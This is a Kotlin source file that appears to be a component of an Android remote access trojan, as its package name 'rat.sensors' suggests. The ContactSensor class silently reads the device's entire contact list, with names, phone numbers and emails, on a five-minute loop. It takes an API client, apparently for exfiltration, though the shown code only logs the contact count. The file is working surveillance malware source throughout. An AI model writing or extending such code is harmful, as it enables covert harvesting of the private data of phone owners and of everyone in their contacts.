package com.rudrax.rat.sensors

import android.content.Context
import android.database.Cursor
import android.provider.ContactsContract
import com.rudrax.rat.network.ApiClient
import com.rudrax.rat.network.Contact
import kotlinx.coroutines.*

class ContactSensor(private val context: Context, private val apiClient: ApiClient) {
    
    private val scope = CoroutineScope(Dispatchers.IO)
    private var isRunning = false
    
    fun start() {
        isRunning = true
        scope.launch {
            while (isActive && isRunning) {
                syncContacts()
                delay(300000) // Sync every 5 minutes
            }
        }
    }
    
    fun stop() {
        isRunning = false
        scope.cancel()
    }
    
    private suspend fun syncContacts() = withContext(Dispatchers.IO) {
        try {
            val cursor: Cursor? = context.contentResolver.query(
                ContactsContract.Contacts.CONTENT_URI,
                arrayOf(
                    ContactsContract.Contacts._ID,
                    ContactsContract.Contacts.DISPLAY_NAME,
                    ContactsContract.Contacts.HAS_PHONE_NUMBER
                ),
                null,
                null,
                null
            )
            
            val contacts = mutableListOf<Contact>()
            
            cursor?.use {
                while (it.moveToNext()) {
                    val id = it.getString(0)
                    val name = it.getString(1) ?: continue
                    val hasPhone = it.getInt(2)
                    
                    var phone = ""
                    var email = ""
                    
                    if (hasPhone > 0) {
                        val phoneCursor = context.contentResolver.query(
                            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                            arrayOf(ContactsContract.CommonDataKinds.Phone.NUMBER),
                            "${ContactsContract.CommonDataKinds.Phone.CONTACT_ID} = ?",
                            arrayOf(id),
                            null
                        )
                        
                        phoneCursor?.use { pc ->
                            if (pc.moveToFirst()) {
                                phone = pc.getString(0) ?: ""
                            }
                        }
                    }
                    
                    // Get email
                    val emailCursor = context.contentResolver.query(
                        ContactsContract.CommonDataKinds.Email.CONTENT_URI,
                        arrayOf(ContactsContract.CommonDataKinds.Email.ADDRESS),
                        "${ContactsContract.CommonDataKinds.Email.CONTACT_ID} = ?",
                        arrayOf(id),
                        null
                    )
                    
                    emailCursor?.use { ec ->
                        if (ec.moveToFirst()) {
                            email = ec.getString(0) ?: ""
                        }
                    }
                    
                    contacts.add(
                        Contact(
                            name = name,
                            phone = phone,
                            email = email
                        )
                    )
                }
            }
            
            if (contacts.isNotEmpty()) {
                android.util.Log.d("ContactSensor", "Synced ${contacts.size} contacts")
            } else {
                android.util.Log.d("ContactSensor", "No contacts to sync")
            }
            
        } catch (e: Exception) {
            android.util.Log.e("ContactSensor", "Error syncing contacts", e)
        }
    }
}